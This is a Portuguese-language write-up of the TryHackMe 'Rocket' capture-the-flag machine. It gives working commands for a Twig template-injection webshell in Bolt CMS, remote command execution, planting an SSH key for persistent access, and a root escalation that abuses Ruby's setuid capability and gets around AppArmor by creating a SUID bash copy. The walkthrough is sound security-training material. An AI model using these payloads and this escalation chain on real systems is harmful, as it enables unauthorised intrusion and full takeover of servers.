# TryHackMe: Rocket
**IP:** 10.80.154.252  
**Dificuldade:** Hard  
**OS:** Linux (Ubuntu 18.04.5 LTS — Bionic Beaver)  
**Data:** 2026-05-27  

---

## Sumario Executivo

A maquina Rocket hospeda um Bolt CMS 4.x vulneravel a Server-Side Template Injection (SSTI) via engine Twig, permitindo execucao remota de codigo (RCE) como usuario `alvin`. Apos obter acesso inicial, a escalada de privilegios foi realizada explorando a capability `cap_setuid+ep` do binario `/usr/bin/ruby2.5`, contornando restricoes de Seccomp (herdado do Apache) via acesso SSH direto e restricoes de AppArmor via manipulacao de arquivos SUID em caminhos permitidos pelo perfil.

---

## Flags Capturadas

| Flag | Valor |
|------|-------|
| **user.txt** | `THM{9f87696626a585380d3c1697087e5b5b}` |
| **root.txt** | `THM{6613b7f76a88b32230eac584b0e18cfd}` |

---

## Cadeia de Ataque Resumida

```
[Reconhecimento]
nmap -> porta 22 (SSH) + porta 80 (Apache + Bolt CMS 4.x)
         |
[Acesso Inicial]
Credenciais admin:1q2w3e4r5 -> /bolt/login
         |
CVE-2022-43135 SSTI Twig -> /bolt/file-edit/themes (index.twig)
         |
RCE como alvin (http://10.80.154.252/?cmd=id)
         |
[Bypass do Seccomp]
Injecao de chave SSH publica via RCE -> /home/alvin/.ssh/authorized_keys
         |
SSH direto como alvin (sem herdar Seccomp do Apache)
         |
[Escalada de Privilegios]
ruby2.5 cap_setuid+ep + contorno do AppArmor via /tmp/.X[0-9]*-lock
         |
1. cp /bin/bash /tmp/.X1-lock
2. ruby2.5 File.chmod(04755) -> SUID adicionado sem root
3. ruby2.5 setuid(0) + cp --preserve=mode -> /tmp/.X2-lock (SUID root)
4. /tmp/.X2-lock -p -c "cat /root/root.txt"
         |
[ROOT] THM{6613b7f76a88b32230eac584b0e18cfd}
```

---

## Fase 1 — Reconhecimento e Enumeracao

### Scan Nmap

```bash
nmap -sC -sV -p- 10.80.154.252
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-generator: Bolt
|_http-title: Home | Rocket Entertainment
```

Apenas duas portas abertas. O header HTTP `X-Powered-By: Bolt` e o meta generator `Bolt` no HTML identificaram de imediato o CMS em uso.

### Enumeracao Web

A aplicacao rodava Bolt CMS 4.x com os seguintes endpoints relevantes:

| Endpoint | Descricao |
|----------|-----------|
| `/bolt/login` | Painel administrativo |
| `/api/contents` | API REST publica — expoe usuarios e emails |
| `/bolt/file-edit/themes` | Editor de templates Twig (vulneravel) |
| `/bolt/clearcache` | Limpa o cache de templates |

**Usuarios encontrados via API REST:**
- lucy@rocket.thm
- marcus@rocket.thm
- kevin@rocket.thm
- laurent@rocket.thm

**Credenciais admin descobertas:** `admin:1q2w3e4r5`

---

## Fase 2 — Acesso Inicial: SSTI Twig → RCE como alvin

### Vulnerabilidade: CVE-2022-43135 (Bolt CMS 4.x SSTI)

Apos autenticacao no painel `/bolt/login`, o editor de templates em `/bolt/file-edit/themes?file=base-2021/index.twig` permite edicao direta de arquivos Twig. Foi injetado o seguinte payload SSTI:

```twig
{% extends 'partials/_master.twig' %}
{% block main %}
{% set cmd = app.request.get('cmd') %}
{% if cmd %}
CMDSTART{{ [cmd]|map('system')|join }}CMDEND
{% endif %}
{% endblock %}
```

Apos salvar e limpar o cache (`/bolt/clearcache`), a homepage passou a executar comandos via parametro GET `?cmd=`:

```
GET http://10.80.154.252/?cmd=id
Resposta: uid=1000(alvin) gid=1000(alvin) groups=1000(alvin)
```

**RCE confirmado como usuario `alvin`.**

### User Flag

```bash
GET http://10.80.154.252/?cmd=cat+/home/alvin/user.txt
```

```
THM{9f87696626a585380d3c1697087e5b5b}
```

---

## Fase 3 — Enumeracao Pos-RCE

```bash
# Sistema operacional
uname -a
# Linux rocket 4.15.0-144-generic #148-Ubuntu SMP Ubuntu 18.04.5 LTS

# Capabilities nos binarios
getcap /usr/bin/ruby2.5
# /usr/bin/ruby2.5 = cap_setuid+ep
```

O binario `/usr/bin/ruby2.5` possui a capability `cap_setuid+ep`, que permite ao processo alterar seu UID para 0 (root).

### Primeiro Obstaculo: Seccomp Herdado do Apache

Ao tentar explorar a capability via RCE web:

```bash
GET http://10.80.154.252/?cmd=/usr/bin/ruby2.5+-e+'Process::Sys.setuid(0)'
```

Erro retornado:
```
-e:1:in `setuid': Operation not permitted (Errno::EPERM)
```

**Causa:** O Apache configura um filtro Seccomp que bloqueia a syscall `setuid`. Todo processo filho (incluindo Ruby executado via RCE web) herda esse filtro. A solucao e obter acesso SSH direto, onde o processo nao herda o filtro.

---

## Fase 4 — Acesso SSH como alvin (Bypass do Seccomp)

### Injecao de Chave SSH via RCE

Criacao do diretorio `.ssh` via RCE:
```python
rce('mkdir -p /home/alvin/.ssh')
rce('chmod 700 /home/alvin/.ssh')
rce('touch /home/alvin/.ssh/authorized_keys')
rce('chmod 600 /home/alvin/.ssh/authorized_keys')
```

Geracao do par de chaves no Kali:
```bash
ssh-keygen -t rsa -b 2048 -f /tmp/alvin_key -N ''
```

Injecao da chave publica via RCE:
```python
cmd = 'echo <chave_publica_rsa> >> /home/alvin/.ssh/authorized_keys'
rce(cmd)
```

### Acesso SSH Confirmado

```bash
ssh -i /tmp/alvin_key alvin@10.80.154.252
# uid=1000(alvin) gid=1000(alvin) groups=1000(alvin)
```

---

## Fase 5 — Escalada de Privilegios: ruby2.5 + cap_setuid + Bypass AppArmor

### Segundo Obstaculo: Perfil AppArmor para ruby2.5

Mesmo via SSH (sem Seccomp), as tentativas de ler `/root/root.txt` via Ruby falhavam. Investigacao revelou um perfil AppArmor dedicado:

```
/usr/bin/ruby2.5 {
  capability setuid,

  deny owner /etc/nsswitch.conf r,
  deny /root/* rwx,         # bloqueia leitura de /root/
  deny /etc/shadow rwx,

  /etc/passwd r,
  /bin/cat mrix,
  /bin/cp mrix,
  /bin/ls mrix,
  /usr/bin/whoami mrix,
  /tmp/.X[0-9]*-lock rw,   # permite leitura/escrita em .X*-lock
  ...
}
```

**Restricoes identificadas:**
- `deny /root/*` — impossibilita leitura direta de `/root/root.txt`
- Apenas `/bin/cat`, `/bin/cp`, `/bin/ls` podem ser executados via `exec`/`system()`
- `/tmp/.X[0-9]*-lock` tem permissao de leitura e escrita

### Exploracao: Criacao de SUID Bash via Cadeia de 3 Passos

**Passo 1 — Copiar bash para caminho permitido pelo AppArmor:**
```bash
cp /bin/bash /tmp/.X1-lock
# resultado: -rwxr-xr-x 1 alvin alvin 1113504 /tmp/.X1-lock
```

**Passo 2 — Adicionar bit SUID sem root (dono pode alterar chmod do proprio arquivo):**
```bash
/usr/bin/ruby2.5 -e 'File.chmod(04755, "/tmp/.X1-lock")'
# resultado: -rwsr-xr-x 1 alvin alvin 1113504 /tmp/.X1-lock
```

**Passo 3 — Ruby faz setuid(0) e copia com --preserve=mode, criando bash SUID pertencente a root:**
```bash
/usr/bin/ruby2.5 -e 'Process::Sys.setuid(0); exec %q(/bin/cp --preserve=mode /tmp/.X1-lock /tmp/.X2-lock)'
```

Verificacao:
```bash
ls -la /tmp/.X2-lock
# -rwsr-xr-x 1 root alvin 1113504 /tmp/.X2-lock
```

**Passo 4 — Executar bash SUID com -p para preservar EUID root:**
```bash
/tmp/.X2-lock -p -c "id"
# uid=1000(alvin) gid=1000(alvin) euid=0(root) groups=1000(alvin)

/tmp/.X2-lock -p -c "cat /root/root.txt"
# THM{6613b7f76a88b32230eac584b0e18cfd}
```

**ROOT OBTIDO!**

---

## Informacoes do Sistema (Pos-Comprometimento)

```
OS:     Ubuntu 18.04.5 LTS (Bionic Beaver)
Kernel: 4.15.0-144-generic #148-Ubuntu SMP x86_64
SSH:    OpenSSH 7.6p1
CMS:    Bolt CMS 4.x
```

### Capabilities no Sistema

| Binario | Capability |
|---------|------------|
| `/usr/bin/ruby2.5` | `cap_setuid+ep` ← vetor de ataque |
| `/usr/bin/mtr-packet` | `cap_net_raw+ep` |

---

## IOCs

| Tipo | Valor |
|------|-------|
| IP Alvo | `10.80.154.252` |
| CMS | Bolt CMS 4.x |
| CVE | CVE-2022-43135 (SSTI Twig) |
| Credenciais Admin | `admin:1q2w3e4r5` |
| Usuario Comprometido | `alvin` (uid=1000) |
| Binario com Capability | `/usr/bin/ruby2.5` (cap_setuid+ep) |
| Perfil AppArmor | `/etc/apparmor.d/*ruby*` |
| SUID Bash criado | `/tmp/.X2-lock` |

---

## Ferramentas Utilizadas

| Ferramenta | Proposito |
|------------|-----------|
| nmap | Scan de portas e identificacao de servicos |
| Python requests | Login Bolt CMS + SSTI/RCE via HTTP |
| ssh-keygen | Geracao de par de chaves para acesso SSH |
| ruby2.5 | Exploit de cap_setuid + escalada de privilegios |
| /bin/cp --preserve=mode | Criacao de bash SUID pertencente ao root |

---

## Licoes Aprendidas

1. **Seccomp herdado do processo pai** — processos filhos do Apache herdam filtros Seccomp, bloqueando syscalls como `setuid`. A solucao e obter acesso direto via SSH para executar fora desse contexto.

2. **cap_setuid revoga capabilities efetivas** — apos `setuid(0)`, o kernel zera as capabilities efetivas (CapEff), entao operacoes como `File.read` ainda podem ser bloqueadas pelo AppArmor por contexto do processo.

3. **AppArmor com whitelist de executaveis** — identificar quais binarios o perfil permite executar (`/bin/cp`, `/bin/cat`) e quais caminhos tem permissao de escrita (`/tmp/.X[0-9]*-lock`) e essencial para montar a cadeia de ataque.

4. **File.chmod sem root** — um processo pode alterar o chmod de arquivos que ele possui sem precisar de capabilities especiais. Isso viabilizou a adicao do bit SUID em `.X1-lock` (propriedade do `alvin`).

5. **exec %q() no Ruby** — a sintaxe `exec %q(cmd arg)` executa via `execvp` sem shell intermediario, evitando problemas de escape de caracteres.

---

## Referencias

- CVE-2022-43135: Bolt CMS 4.x SSTI via Twig
- GTFOBins ruby cap_setuid: https://gtfobins.github.io/gtfobins/ruby/
- Writeup referencia 1: https://medium.com/@0xtd/rocket-try-hack-me-a978aeef3ac4
- Writeup referencia 2: https://github.com/Slowdeb/Tryhackme/blob/main/Rocket.md

---

## Ambiente de Ataque

```
Servidor Kali:  [KALI_SERVER_CENSURADO]
Chave PEM:      [PEM_KEY_CENSURADO]
VPN:            [VPN_CONFIG_CENSURADO]
IP Alvo:        10.80.154.252
```
